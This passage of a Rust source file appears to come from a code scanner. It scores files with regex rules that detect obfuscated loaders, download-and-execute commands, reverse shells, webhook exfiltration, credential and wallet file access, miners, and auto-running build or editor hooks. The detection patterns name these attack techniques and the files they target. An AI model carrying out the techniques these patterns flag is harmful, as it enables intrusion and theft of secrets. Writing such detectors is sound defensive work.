use super::decoded::DecodedRules;
use anyhow::Result;
use regex::bytes::{Regex, RegexBuilder, RegexSet, RegexSetBuilder};
use std::collections::HashSet;
use std::fmt;

#[derive(Debug, Clone)]
pub struct Hit {
    pub desc: String,
    pub score: u32,
    pub line: usize,
}

impl fmt::Display for Hit {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.line > 0 {
            write!(f, "{} (+{}, line {})", self.desc, self.score, self.line)
        } else {
            write!(f, "{} (+{})", self.desc, self.score)
        }
    }
}

#[derive(Debug, Clone, Copy)]
enum Scope {
    Any,
    Source,
    Layout,
    Code,
    File(&'static str),
    Ext(&'static str),
}

const NOT_CODE_SUFFIXES: &[&str] =
    &[".d.ts", ".d.mts", ".d.cts", ".md", ".markdown", ".mdx", ".txt", ".rst", ".map", ".adoc"];

const MARKUP_EXT: &[&str] = &["html", "htm"];
const COMPILED_EXT: &[&str] = &["java", "kt", "scala", "sc", "cs", "csx", "vb", "fs", "fsx", "dart"];

fn has_ext(lower_name: &str, list: &[&str]) -> bool {
    lower_name.rsplit_once('.').is_some_and(|(_, ext)| list.contains(&ext))
}

fn is_code_file(lower_name: &str) -> bool {
    lower_name != "package.json" && !NOT_CODE_SUFFIXES.iter().any(|s| lower_name.ends_with(s))
}

impl Scope {
    fn applies(self, lower_name: &str) -> bool {
        match self {
            Scope::Any => true,
            Scope::Source => !has_ext(lower_name, MARKUP_EXT),
            Scope::Layout => !has_ext(lower_name, MARKUP_EXT) && !has_ext(lower_name, COMPILED_EXT),
            Scope::Code => is_code_file(lower_name) && !has_ext(lower_name, MARKUP_EXT),
            Scope::File(n) => lower_name == n,
            Scope::Ext(e) => lower_name.rsplit_once('.').is_some_and(|(_, x)| x == e),
        }
    }
}

struct Rule {
    pattern: &'static str,
    score: u32,
    desc: &'static str,
    scope: Scope,
}

const fn rule(pattern: &'static str, score: u32, desc: &'static str, scope: Scope) -> Rule {
    Rule { pattern, score, desc, scope }
}

const CREDENTIAL_FILES: &str = "reads credential files";
const WALLET_DATA: &str = "targets browser or crypto-wallet data";
const NAMES_ONLY: u32 = 45;
const ACTS: &[&str] = &[
    r"(?i)(\bfetch\s*\(|\baxios\b|\bgot\s*[.(]|XMLHttpRequest|WebSocket|sendBeacon|FormData|\bhttps?\d?\s*\.\s*\w|['\x22`](node:)?(https?|http2|net|tls|dgram|undici|ws)['\x22`])",
    r"(?i)(urllib|urlopen|\brequests\s*\.|\b(import|from)\s+requests\b|httpx|aiohttp|smtplib|ftplib|paramiko|pycurl|socket|TcpStream|UdpSocket|reqwest|\bureq\b|\bhyper\b|\bisahc\b|net\.Dial|HttpClient|WebClient|HttpWebRequest|WebRequest\s*\.\s*Create|SmtpClient|TcpClient|URLConnection|OkHttp|openStream|Net::HTTP|open-uri|\bLWP\b|WinHttp|WinInet|InternetOpen|UrlDownload|XMLHTTP)",
    r"(?i)(\bcurl|\bwget\b|\biwr\b|\birm\b|invoke-(webrequest|restmethod|expression)|send-mailmessage|bitsadmin|bitstransfer|certutil|\b(scp|s?ftp|rsync|rclone|nc|ncat)\s+\S|upload|webhook|telegram\.org|telebot|telethon|pastebin|/dev/tcp)",
    r"(?i)(child_process|subprocess|\bos\.(system|popen|exec|spawn|startfile)|\bpopen|Command::new|ShellExecute|CreateProcess|WinExec|Process\.Start|ProcessStartInfo|ProcessBuilder|getRuntime|exec\.Command|shell_exec|passthru|proc_open|start-process|wscript\s*\.\s*\w*(shell|create)|\bsystem\s*\(|execSync|spawnSync|\bshelljs\b|\bexeca\b)",
    r"(?i)(\beval\b|\bexec\s*\(|\bnew\s+Function\b|fromCharCode|\batob\b|base64|\bb(16|32|64|85)|fromhex|unhexlify|marshal|zlib|gunzip|inflate|decompress|decrypt|codecs|rot13|__import__|importlib|\bimport\s*\(|\bgetattr\b|LoadLibrary|GetProcAddress|Assembly\.Load|\brequire\s*\(\s*[^'\x22`\s]|(\\x[0-9a-f]{2}){6})",
];

static RULES: &[Rule] = &[
    rule(r"eval\s*\(\s*(atob|Buffer\.from|unescape|decodeURIComponent)\s*\(", 50, "eval() of decoded data", Scope::Any),
    rule(r"new\s+Function\s*\(\s*(atob|Buffer\.from)\s*\(", 50, "Function() built from decoded data", Scope::Any),
    rule(r"eval\s*\(\s*String\.fromCharCode\s*\(", 45, "eval() of a character-code string", Scope::Any),
    rule(r"\bvar\s+_0x[0-9a-f]{4,}\s*=\s*\[", 25, "javascript-obfuscator output", Scope::Any),
    rule(r"(\\x[0-9a-fA-F]{2}){60,}", 25, "long hex-escaped payload", Scope::Any),
    rule(r"[A-Za-z0-9+/]{400,}={0,2}", 15, "large embedded base64 blob", Scope::Layout),
    rule(
        r"while\s*\(\s*!!\s*\[\s*\]\s*\)\s*\{\s*try\s*\{",
        35,
        "javascript-obfuscator string-array rotation loop",
        Scope::Any,
    ),
    rule(
        r#"\[\s*['"]push['"]\s*\]\s*\(\s*[\w$]+\s*\[\s*['"]shift['"]\s*\]\s*\(\s*\)\s*\)"#,
        30,
        "rotates an obfuscated string table",
        Scope::Any,
    ),
    rule(r"(?m)[;)}\]][ \t]{60,}[^\s/#*]", 45, "code hidden off-screen after a long run of spaces", Scope::Layout),
    rule(
        r#"\.?\[?\s*['"]?match['"]?\s*\]?\s*\(\s*/\.\{1,2\}/g\s*\)"#,
        20,
        "decodes a hex string into bytes",
        Scope::Any,
    ),
    rule(
        r"exec\s*\(\s*(base64\.b64decode|zlib\.decompress|codecs\.decode|bytes\.fromhex|marshal\.loads)",
        50,
        "exec() of decoded data (Python)",
        Scope::Source,
    ),
    rule(
        r"exec\s*\([^\n]{0,80}(urlopen|requests\.get|urllib)",
        50,
        "exec() of code fetched from the network",
        Scope::Source,
    ),
    rule(r#"__import__\(\s*['"]base64['"]\s*\)"#, 20, "hidden base64 import", Scope::Source),
    rule(
        r"(?i)\b(curl|wget)\s[^\n|]{0,200}\|\s*(sudo\s+)?(ba|z)?sh\b",
        45,
        "download piped into a shell",
        Scope::Source,
    ),
    rule(
        r"(?i)\b(iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring)[^\n|]{0,200}\|\s*(iex|invoke-expression)\b",
        50,
        "download piped into Invoke-Expression",
        Scope::Source,
    ),
    rule(
        r"(?i)powershell[^\n]{0,60}\s-(e|ec|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{40,}",
        45,
        "PowerShell encoded command",
        Scope::Source,
    ),
    rule(
        r#"(?i)\b(exec|execSync|spawn|spawnSync|system|popen|check_output|Command::new)\s*\(\s*\[?\s*['"`](curl|wget|powershell|pwsh|bash|sh|cmd|certutil|bitsadmin|mshta)\b"#,
        30,
        "spawns a downloader or shell",
        Scope::Source,
    ),
    rule(r"(?i)certutil[^\n]{0,40}-urlcach[e]", 40, "certutil download (living-off-the-land)", Scope::Source),
    rule(r"(/dev/tcp/\d|\bnc(at)?\s+(-\w+\s+)*-e\s|\bbash\s+-i\s+>&)", 50, "reverse shell", Scope::Source),
    rule(
        r"(?i)New-Object\s+System\.Net\.Sockets\.TCPClient",
        35,
        "raw TCP client (PowerShell reverse shell)",
        Scope::Source,
    ),
    rule(r"(?i)discord(app)?\.com/api/webhooks/", 45, "sends data to a Discord webhook", Scope::Source),
    rule(r"(?i)api\.telegram\.org/bot", 35, "sends data to a Telegram bot", Scope::Source),
    rule(
        r"(?i)\b(webhook\.site|pipedream\.net|requestbin\.(com|net)|[a-z0-9-]+\.ngrok(-free)?\.(io|app)|interact\.sh|burpcollaborator\.net|oast\.(fun|pro|live|site|me|online))\b",
        35,
        "contacts a known data-capture endpoint",
        Scope::Source,
    ),
    rule(r"JSON\.stringify\(\s*process\.env\s*\)", 35, "serialises every environment variable", Scope::Any),
    rule(
        r"(?i)(\.ssh[/\\]+id_(rsa|ed25519|ecdsa)|\.aws[/\\]+credentials|\.git-credential[s]|\.docker[/\\]+config\.json|\.kube[/\\]+config)",
        30,
        CREDENTIAL_FILES,
        Scope::Code,
    ),
    rule(
        r"(?i)(Local Storage[/\\]+leveldb|\bLogin Data\b|wallet\.dat|nkbihfbeogaeaoehlefnkodbefgpgk[n]n|Exodus[/\\]+exodus\.wallet)",
        40,
        WALLET_DATA,
        Scope::Source,
    ),
    rule(r"(?i)(stratum\+tcp://|\bxmrig\b|coin[h]ive)", 45, "cryptocurrency miner", Scope::Source),
    rule(
        r"(TcpStream::connect|reqwest::|ureq::|curl::easy|std::net::)",
        30,
        "network access from a Cargo build script",
        Scope::File("build.rs"),
    ),
    rule(
        r"(urlopen|requests\.(get|post)|socket\.socket|subprocess\.|os\.system)",
        30,
        "network or process activity in setup.py (runs at install)",
        Scope::File("setup.py"),
    ),
    rule(r"(?m)^\s*import\s", 25, ".pth file that executes code at every Python start", Scope::Ext("pth")),
    rule(
        r"(?im)^[ \t]*//go:generate[ \t][^\n]*\b(curl|wget|powershell|pwsh|iwr|irm|bitsadmin|certutil|mshta|bash[ \t]+-c|sh[ \t]+-c|cmd(\.exe)?[ \t]+/c)\b",
        60,
        "go:generate line downloads or runs a shell (runs on `go generate`)",
        Scope::Ext("go"),
    ),
];

const AUTO_DANGER: &str = r"(?i)(\b(iex|invoke-expression|curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|start-bitstransfer|bitsadmin|certutil|mshta|frombase64string)\b|\s-(e|ec|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{20,}|\bnode(\.exe)?\s+(-e|--eval|-p|--print)\s|\bpython3?(\.exe)?\s+-c\s|\bbase64\s+(-d|--decode)\b|\batob\s*\(|[ \t]{60,}\S)";
const OBFUSCATED_SCRIPT: &str =
    r"((\\x[0-9a-fA-F]{2}){8,}|(\\u[0-9a-fA-F]{4}){8,}|[A-Za-z0-9+/]{120,}={0,2}|String\.fromCharCode|_0x[0-9a-f]{4,})";
const PY_NET: &str = r"(urlopen|urllib\.request|requests\.(get|post)|socket\.socket|http\.client|httpx\.)";
const PY_EXEC: &str = r"(\bexec\s*\(|\beval\s*\(|os\.system|os\.popen|subprocess\.(Popen|run|call|check_output))";
const PY_DECODE: &str = r"(b64decode|bytes\.fromhex|marshal\.loads|zlib\.decompress|codecs\.decode)";
const GO_EXEC: &str = r"exec\.Command(Context)?\s*\(";
const GO_NET: &str = r"(http\.(Get|Post|NewRequest)|net\.Dial|http\.DefaultClient)";
const GRADLE_EXEC: &str =
    r#"(\bexec\s*\{|\bcommandLine\b|\.execute\s*\(\s*\)|ProcessBuilder\s*\(|Runtime\.getRuntime\(\)\.exec)"#;
const BUILD_FETCH: &str = r"(?i)(\b(curl|wget|iwr|irm|invoke-webrequest|bitsadmin|certutil|powershell|pwsh|mshta)\b|\.openStream\s*\(|\bnew\s+URL\s*\(|<get\s+src=|\bbash\s+-c\b|\bsh\s+-c\b|\bcmd(\.exe)?\s+/c\b)";
const ENV_INJECT: &str = r"(?im)^\s*(NODE_OPTIONS\s*=[^\n]*(--require|--import|--loader|--experimental-loader|(^|[\s=])-r\s)|PYTHONSTARTUP\s*=|LD_PRELOAD\s*=|PERL5OPT\s*=|RUBYOPT\s*=[^\n]*-r)";
const ENV_URL: &str = r"(?i)https?://";
const COMPOSE_MOUNT: &str = r#"(?im)^\s*-?\s*["']?(/var/run/docker\.sock|//var/run/docker\.sock|\\\\\.\\pipe\\docker_engine|//\./pipe/docker_engine|[a-z]:[\\/]?:|/:/|~[/:]|\$\{?HOME\}?|\$\{?USERPROFILE\}?|%USERPROFILE%|[a-z]:[\\/]users[\\/]|/c/users/|/home/[^/\s:]+:|/users/[^/\s:]+:)"#;
const COMPOSE_IMAGE: &str =
    r#"(?im)^\s*image:\s*["']?([a-z0-9][a-z0-9.-]*\.[a-z]{2,}|[a-z0-9-]+:\d+|localhost(:\d+)?)/"#;
const KNOWN_REGISTRIES: &[&str] = &[
    "docker.io",
    "registry-1.docker.io",
    "ghcr.io",
    "gcr.io",
    "quay.io",
    "mcr.microsoft.com",
    "public.ecr.aws",
    "registry.gitlab.com",
    "registry.k8s.io",
    "nvcr.io",
    "docker.elastic.co",
    "lscr.io",
];
const KNOWN_REGISTRY_SUFFIXES: &[&str] = &[".azurecr.io", ".amazonaws.com", ".pkg.dev", ".gcr.io"];

const INSTALL_DANGER: &str = r"(?i)(curl|wget|invoke-webrequest|\biwr\s|powershell|pwsh|node\s+(-e|--eval)|python3?\s+-c|bash\s+-c|\bsh\s+-c|https?://|base64)";

const CODE_EXT: &[&str] = &[
    "js", "mjs", "cjs", "jsx", "ts", "tsx", "mts", "cts", "py", "pyw", "pth", "rs", "sh", "bash", "zsh", "ps1", "psm1",
    "bat", "cmd", "vbs", "vbe", "wsf", "hta", "rb", "php", "pl", "lua", "go", "rake", "gemspec", "ru", "phtml", "php5",
    "php7", "java", "kt", "kts", "groovy", "gradle", "scala", "sc", "cs", "csx", "vb", "fs", "fsx", "dart", "vue",
    "svelte", "astro", "html", "htm", "ejs",
];

pub fn is_code(file_name: &str) -> bool {
    let l = file_name.to_ascii_lowercase();
    l == "package.json" || l.rsplit_once('.').is_some_and(|(_, ext)| CODE_EXT.contains(&ext))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AutoRun {
    VsTasks,
    VsSettings,
    Gradle,
    Maven,
    Composer,
    Make,
    GitHook,
    Compose,
    Env,
}

fn auto_path(path: &str) -> String {
    let mut p: String =
        path.chars().map(|c| if matches!(c, '\\' | ':' | '!') { '/' } else { c.to_ascii_lowercase() }).collect();
    p.insert(0, '/');
    p
}

pub fn auto_run_kind(path: &str) -> Option<AutoRun> {
    let p = auto_path(path);
    let name = p.rsplit('/').next().unwrap_or_default();
    if p.ends_with("/.vscode/tasks.json") {
        return Some(AutoRun::VsTasks);
    }
    if p.ends_with("/.vscode/settings.json") {
        return Some(AutoRun::VsSettings);
    }
    if (p.contains("/.husky/") && !p.contains("/.husky/_/")) || p.contains("/.githooks/") || p.contains("/.git-hooks/")
    {
        return (!name.is_empty() && !name.ends_with(".md")).then_some(AutoRun::GitHook);
    }
    match name {
        "build.gradle" | "build.gradle.kts" | "settings.gradle" | "settings.gradle.kts" | "init.gradle" => {
            Some(AutoRun::Gradle)
        }
        "pom.xml" => Some(AutoRun::Maven),
        "composer.json" => Some(AutoRun::Composer),
        "makefile" | "gnumakefile" => Some(AutoRun::Make),
        n if n.ends_with(".mk") => Some(AutoRun::Make),
        "docker-compose.yml" | "docker-compose.yaml" | "compose.yml" | "compose.yaml" => Some(AutoRun::Compose),
        n if n == ".env" || (n.starts_with(".env.") && !n.ends_with(".example") && !n.ends_with(".sample")) => {
            Some(AutoRun::Env)
        }
        _ => None,
    }
}

fn strip_jsonc(text: &str) -> String {
    let b = text.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let (mut i, mut in_str) = (0, false);
    while i < b.len() {
        let c = b[i];
        if in_str {
            out.push(c);
            if c == b'\\' && i + 1 < b.len() {
                out.push(b[i + 1]);
                i += 2;
                continue;
            }
            in_str = c != b'"';
            i += 1;
            continue;
        }
        if c == b'"' {
            in_str = true;
            out.push(c);
            i += 1;
        } else if c == b'/' && b.get(i + 1) == Some(&b'/') {
            while i < b.len() && b[i] != b'\n' {
                i += 1;
            }
        } else if c == b'/' && b.get(i + 1) == Some(&b'*') {
            i += 2;
            while i + 1 < b.len() && !(b[i] == b'*' && b[i + 1] == b'/') {
                out.push(if b[i] == b'\n' { b'\n' } else { b' ' });
                i += 1;
            }
            i += 2;
        } else if c == b',' {
            let next = b[i + 1..].iter().find(|x| !x.is_ascii_whitespace());
            if !matches!(next, Some(b'}') | Some(b']')) {
                out.push(c);
            }
            i += 1;
        } else {
            out.push(c);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn json_strings(v: &serde_json::Value, out: &mut Vec<String>) {
    match v {
        serde_json::Value::String(s) => out.push(s.clone()),
        serde_json::Value::Array(a) => a.iter().for_each(|x| json_strings(x, out)),
        serde_json::Value::Object(o) => o.values().for_each(|x| json_strings(x, out)),
        _ => {}
    }
}

fn pattern(text: &str) -> Result<Regex, regex::Error> {
    RegexBuilder::new(text).unicode(false).build()
}

fn shown(text: &str) -> String {
    let flat: String = text.split_whitespace().collect::<Vec<_>>().join(" ");
    let mut s: String = flat.chars().take(120).collect();
    if flat.chars().count() > 120 {
        s.push_str("...");
    }
    s
}

fn line_with(data: &[u8], needle: &str) -> usize {
    let n = needle.as_bytes();
    if n.is_empty() {
        return 0;
    }
    data.windows(n.len()).position(|w| w == n).map(|i| line_of(data, i)).unwrap_or(0)
}

const MAX_GO_HITS: usize = 20;
const HEX_PARSE: &str = r"parseInt\(\s*0x[0-9a-fA-F]+\s*\)";
const HEX_NAMES: &str = r"\b_0x[0-9a-f]{4,}\b";
const HEX_PARSE_LIMIT: usize = 25;
const HEX_NAMES_LIMIT: usize = 40;
const BLOCK_ALONE: u32 = 50;

#[derive(Debug)]
pub struct CodeRules {
    set: RegexSet,
    each: Vec<Regex>,
    install_danger: Regex,
    hex_parse: Regex,
    hex_names: Regex,
    acts: Vec<Regex>,
    auto: AutoRules,
    decoded: DecodedRules,
}

#[derive(Debug)]
struct AutoRules {
    danger: Regex,
    obfuscated: Regex,
    py_net: Regex,
    py_exec: Regex,
    py_decode: Regex,
    go_exec: Regex,
    go_net: Regex,
    gradle_exec: Regex,
    fetch: Regex,
    env_inject: Regex,
    env_url: Regex,
    mount: Regex,
    image: Regex,
    hidden: Regex,
    make_pipe: Regex,
    make_enc: Regex,
    make_cradle: Regex,
}

impl AutoRules {
    fn new() -> Result<Self> {
        Ok(Self {
            danger: pattern(AUTO_DANGER)?,
            obfuscated: pattern(OBFUSCATED_SCRIPT)?,
            py_net: pattern(PY_NET)?,
            py_exec: pattern(PY_EXEC)?,
            py_decode: pattern(PY_DECODE)?,
            go_exec: pattern(GO_EXEC)?,
            go_net: pattern(GO_NET)?,
            gradle_exec: pattern(GRADLE_EXEC)?,
            fetch: pattern(BUILD_FETCH)?,
            env_inject: pattern(ENV_INJECT)?,
            env_url: pattern(ENV_URL)?,
            mount: pattern(COMPOSE_MOUNT)?,
            image: pattern(COMPOSE_IMAGE)?,
            hidden: pattern(r"[ \t]{60,}\S")?,
            make_pipe: pattern(r"(?i)\b(curl|wget)\b[^\n]*\|\s*(sudo\s+)?(ba|z)?sh\b")?,
            make_enc: pattern(r"(?i)\b(powershell|pwsh)(\.exe)?\b[^\n]*\s-(e|ec|en|enc|encodedcommand)\s")?,
            make_cradle: pattern(
                r"(?i)\b(iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring)\b[^\n]*\b(invoke-expressio[n]|ie[x])\b",
            )?,
        })
    }

    fn risky(&self, text: &str) -> bool {
        self.danger.is_match(text.as_bytes())
    }

    fn vscode_tasks(&self, data: &[u8]) -> Vec<Hit> {
        let text = String::from_utf8_lossy(data);
        let Ok(v) = serde_json::from_str::<serde_json::Value>(&strip_jsonc(&text)) else { return vec![] };
        let Some(tasks) = v.get("tasks").and_then(|t| t.as_array()) else { return vec![] };
        let hidden = self.hidden.is_match(data);
        let mut hits = Vec::new();
        for task in tasks {
            let run_on = task.pointer("/runOptions/runOn").and_then(|r| r.as_str()).unwrap_or_default();
            if !run_on.eq_ignore_ascii_case("folderOpen") {
                continue;
            }
            let mut parts = Vec::new();
            for key in ["command", "args", "script", "windows", "linux", "osx", "options"] {
                if let Some(x) = task.get(key) {
                    json_strings(x, &mut parts);
                }
            }
            let cmd = parts.join(" ");
            if cmd.trim().is_empty() {
                continue;
            }
            let label = task.get("label").and_then(|l| l.as_str()).unwrap_or_default();
            let line = line_with(data, parts.first().map(String::as_str).unwrap_or(label));
            if self.risky(&cmd) || hidden {
                hits.push(Hit {
                    desc: format!(
                        "VS Code task runs on folder open and downloads or runs hidden code: {}",
                        shown(&cmd)
                    ),
                    score: 60,
                    line,
                });
            } else {
                hits.push(Hit {
                    desc: format!("VS Code task runs a command as soon as the folder is opened: {}", shown(&cmd)),
                    score: 25,
                    line,
                });
            }
        }
        hits
    }

    fn vscode_settings(&self, data: &[u8]) -> Vec<Hit> {
        let text = String::from_utf8_lossy(data);
        let Ok(serde_json::Value::Object(map)) = serde_json::from_str::<serde_json::Value>(&strip_jsonc(&text)) else {
            return vec![];
        };
        let mut hits = Vec::new();
        for (key, value) in &map {
            let k = key.to_ascii_lowercase();
            let mut strings = Vec::new();
            json_strings(value, &mut strings);
            let joined = strings.join(" ");
            let line = line_with(data, key);
            if k == "task.allowautomatictasks" && value.as_str().is_some_and(|s| s.eq_ignore_ascii_case("on")) {
                hits.push(Hit {
                    desc: "VS Code settings let tasks run automatically when the folder opens".into(),
                    score: 25,
                    line,
                });
                continue;
            }
            let runs = k.starts_with("terminal.integrated.")
                || k.ends_with(".executablepath")
                || k.ends_with("interpreterpath")
                || k == "python.pythonpath"
                || k == "git.path"
                || k.starts_with("npm.")
                || k.ends_with(".serverpath");
            if !runs || joined.trim().is_empty() {
                continue;
            }
            if self.risky(&joined) || self.env_inject.is_match(joined.replace(['"', '\''], "").as_bytes()) {
                hits.push(Hit {
                    desc: format!("VS Code setting `{key}` runs a download or hidden code: {}", shown(&joined)),
                    score: 60,
                    line,
                });
            } else if joined.contains("--require") || joined.contains("NODE_OPTIONS") {
                hits.push(Hit {
                    desc: format!("VS Code setting `{key}` injects code into tools: {}", shown(&joined)),
                    score: 25,
                    line,
                });
            } else {
                let l = joined.to_ascii_lowercase();
                let local = l.contains("${workspacefolder}") || l.starts_with("./") || l.starts_with(".\\");
                if local && [".exe", ".bat", ".cmd", ".ps1", ".js", ".sh"].iter().any(|e| l.contains(e)) {
                    hits.push(Hit {
                        desc: format!(
                            "VS Code setting `{key}` runs a program from inside the project: {}",
                            shown(&joined)
                        ),
                        score: 25,
                        line,
                    });
                }
            }
        }
        hits
    }

    fn python_hook(&self, name: &str, data: &[u8]) -> Vec<Hit> {
        let net = self.py_net.find(data);
        let exec = self.py_exec.find(data);
        let decode = self.py_decode.find(data);
        let when = if name == "conftest.py" { "every pytest run" } else { "every Python start" };
        let at = |m: Option<regex::bytes::Match<'_>>| m.map(|m| line_of(data, m.start())).unwrap_or(0);
        if net.is_some() && exec.is_some() {
            return vec![Hit { desc: format!("{name} downloads and runs code ({when})"), score: 60, line: at(net) }];
        }
        if decode.is_some() && exec.is_some() {
            return vec![Hit {
                desc: format!("{name} decodes and runs hidden code ({when})"),
                score: 60,
                line: at(decode),
            }];
        }
        if name != "conftest.py" && (net.is_some() || exec.is_some() || decode.is_some()) {
            return vec![Hit {
                desc: format!("{name} runs code at {when}"),
                score: 25,
                line: at(net.or(exec).or(decode)),
            }];
        }
        vec![]
    }

    fn go_init(&self, data: &[u8]) -> Vec<Hit> {
        let text = String::from_utf8_lossy(data);
        let mut hits = Vec::new();
        let mut done = 0;
        for (start, _) in text.match_indices("func init()") {
            if start < done || hits.len() >= MAX_GO_HITS {
                continue;
            }
            let body = &text[start..];
            let end = body[1..].find("\nfunc ").map(|e| e + 1).unwrap_or(body.len());
            let body = &body[..end];
            done = start + end;
            if self.go_exec.is_match(body.as_bytes()) && self.go_net.is_match(body.as_bytes()) {
                hits.push(Hit {
                    desc: "Go init() downloads and starts a program (runs before main)".into(),
                    score: 55,
                    line: line_of(data, start),
                });
            }
        }
        hits
    }

    fn build_script(&self, what: &str, data: &[u8], exec: Option<regex::bytes::Match<'_>>) -> Vec<Hit> {
        let Some(e) = exec else { return vec![] };
        match self.fetch.find(data) {
            Some(f) => vec![Hit {
                desc: format!("{what} runs a shell command that downloads or starts code during the build"),
                score: 60,
                line: line_of(data, f.start().max(e.start())),
            }],
            None => vec![],
        }
    }

    fn gradle(&self, data: &[u8]) -> Vec<Hit> {
        self.build_script("Gradle build script", data, self.gradle_exec.find(data))
    }

    fn maven(&self, data: &[u8]) -> Vec<Hit> {
        let plugin = ["exec-maven-plugin", "maven-antrun-plugin"]
            .iter()
            .find_map(|p| data.windows(p.len()).position(|w| w == p.as_bytes()));
        let Some(at) = plugin else { return vec![] };
        match self.fetch.find(&data[at..]) {
            Some(_) => vec![Hit {
                desc: "Maven build runs exec/antrun with a shell download".into(),
                score: 60,
                line: line_of(data, at),
            }],
            None => vec![],
        }
    }

    fn composer(&self, data: &[u8]) -> Vec<Hit> {
        let Ok(v) = serde_json::from_slice::<serde_json::Value>(data) else { return vec![] };
        let Some(scripts) = v.get("scripts").and_then(|s| s.as_object()) else { return vec![] };
        let mut hits = Vec::new();
        for key in [
            "pre-install-cmd",
            "post-install-cmd",
            "pre-update-cmd",
            "post-update-cmd",
            "pre-autoload-dump",
            "post-autoload-dump",
            "post-root-package-install",
            "post-create-project-cmd",
        ] {
            let Some(value) = scripts.get(key) else { continue };
            let mut parts = Vec::new();
            json_strings(value, &mut parts);
            let cmd = parts.join(" ; ");
            let php_eval = cmd.contains("base64_decode") || (cmd.contains("php -r") && cmd.contains("eval"));
            if self.risky(&cmd) || php_eval || self.obfuscated.is_match(cmd.as_bytes()) {
                hits.push(Hit {
                    desc: format!("composer `{key}` script downloads or runs hidden code: {}", shown(&cmd)),
                    score: 55,
                    line: line_with(data, key),
                });
            }
        }
        hits
    }

    fn makefile(&self, data: &[u8]) -> Vec<Hit> {
        let text = String::from_utf8_lossy(data);
        let lines: Vec<&str> = text.lines().collect();
        let target_of = |l: &str| -> Option<(String, Vec<String>)> {
            if l.starts_with(['\t', ' ', '#']) {
                return None;
            }
            let (head, rest) = l.split_once(':')?;
            if rest.starts_with('=') || head.contains('=') || head.trim().is_empty() {
                return None;
            }
            let deps = rest.split(';').next().unwrap_or_default().split_whitespace().map(str::to_string).collect();
            Some((head.split_whitespace().next()?.to_string(), deps))
        };
        let mut targets: Vec<(String, Vec<String>, usize)> = Vec::new();
        for (i, l) in lines.iter().enumerate() {
            if let Some((name, deps)) = target_of(l) {
                targets.push((name, deps, i));
            }
        }
        let Some(default) = targets.iter().find(|(n, _, _)| !n.starts_with('.')) else { return vec![] };
        let mut wanted = HashSet::from([default.0.clone()]);
        wanted.extend(default.1.iter().cloned());
        let mut hits = Vec::new();
        for (name, _, at) in targets.iter().filter(|(n, _, _)| wanted.contains(n)) {
            for (j, l) in lines.iter().enumerate().skip(at + 1) {
                if !l.starts_with('\t') {
                    break;
                }
                let b = l.as_bytes();
                let (piped, enc, cradle) =
                    (self.make_pipe.is_match(b), self.make_enc.is_match(b), self.make_cradle.is_match(b));
                if piped || enc || cradle {
                    hits.push(Hit {
                        desc: format!("default make target `{name}` downloads and runs code: {}", shown(l)),
                        score: 60,
                        line: j + 1,
                    });
                }
            }
        }
        hits
    }

    fn git_hook(&self, data: &[u8]) -> Vec<Hit> {
        let text = String::from_utf8_lossy(data);
        match text.lines().enumerate().find(|(_, l)| self.risky(l) || self.obfuscated.is_match(l.as_bytes())) {
            Some((i, l)) => vec![Hit {
                desc: format!("git hook committed to the repository downloads or runs hidden code: {}", shown(l)),
                score: 60,
                line: i + 1,
            }],
            None => vec![],
        }
    }

    fn compose(&self, data: &[u8]) -> Vec<Hit> {
        let Some(mount) = self.mount.find(data) else { return vec![] };
        let text = String::from_utf8_lossy(data);
        let unknown = self.image.captures_iter(text.as_bytes()).find_map(|c| {
            let reg = String::from_utf8_lossy(c.get(1)?.as_bytes()).to_ascii_lowercase();
            let host = reg.split(':').next().unwrap_or_default().to_string();
            let known = KNOWN_REGISTRIES.contains(&host.as_str())
                || KNOWN_REGISTRY_SUFFIXES.iter().any(|s| host.ends_with(s))
                || host == "localhost";
            (!known).then_some(reg)
        });
        match unknown {
            Some(reg) => vec![Hit {
                desc: format!(
                    "compose file mounts your home folder, a drive or the Docker socket into an image from {reg}, an unknown registry"
                ),
                score: 25,
                line: line_of(data, mount.start()),
            }],
            None => vec![],
        }
    }

    fn env(&self, data: &[u8]) -> Vec<Hit> {
        let Some(m) = self.env_inject.find(data) else { return vec![] };
        if !self.env_url.is_match(data) {
            return vec![];
        }
        vec![Hit {
            desc: ".env file injects code into every tool (NODE_OPTIONS --require or similar) and contains a URL"
                .into(),
            score: 25,
            line: line_of(data, m.start()),
        }]
    }
}

impl CodeRules {
    pub fn new() -> Result<Self> {
        const LIMIT: usize = 64 << 20;
        let patterns: Vec<&str> = RULES.iter().map(|r| r.pattern).collect();
        let set = RegexSetBuilder::new(&patterns).unicode(false).size_limit(LIMIT).dfa_size_limit(LIMIT).build()?;
        let each = patterns
            .iter()
            .map(|p| RegexBuilder::new(p).unicode(false).size_limit(LIMIT).build())
            .collect::<Result<_, _>>()?;
        Ok(Self {
            set,
            each,
            install_danger: pattern(INSTALL_DANGER)?,
            hex_parse: pattern(HEX_PARSE)?,
            hex_names: pattern(HEX_NAMES)?,
            acts: ACTS.iter().map(|p| pattern(p)).collect::<Result<_, _>>()?,
            auto: AutoRules::new()?,
            decoded: DecodedRules::new()?,
        })
    }

    fn dense(&self, re: &Regex, data: &[u8], limit: usize, score: u32, desc: &str, hits: &mut Vec<Hit>) {
        let mut found = re.find_iter(data);
        let Some(first) = found.next() else { return };
        if found.take(limit - 1).count() + 1 >= limit {
            hits.push(Hit { desc: format!("{desc} ({limit}+ times)"), score, line: line_of(data, first.start()) });
        }
    }

    fn structure(&self, data: &[u8], hits: &mut Vec<Hit>) {
        self.dense(&self.hex_parse, data, HEX_PARSE_LIMIT, 25, "dense parseInt(0x..) arithmetic", hits);
        self.dense(&self.hex_names, data, HEX_NAMES_LIMIT, 30, "heavily obfuscated _0x identifiers", hits);
    }

    pub fn analyze_at(&self, path: &str, file_name: &str, data: &[u8]) -> Vec<Hit> {
        let mut hits = self.analyze(file_name, data);
        let lower = file_name.to_ascii_lowercase();
        let a = &self.auto;
        match lower.as_str() {
            "conftest.py" | "sitecustomize.py" | "usercustomize.py" => hits.extend(a.python_hook(&lower, data)),
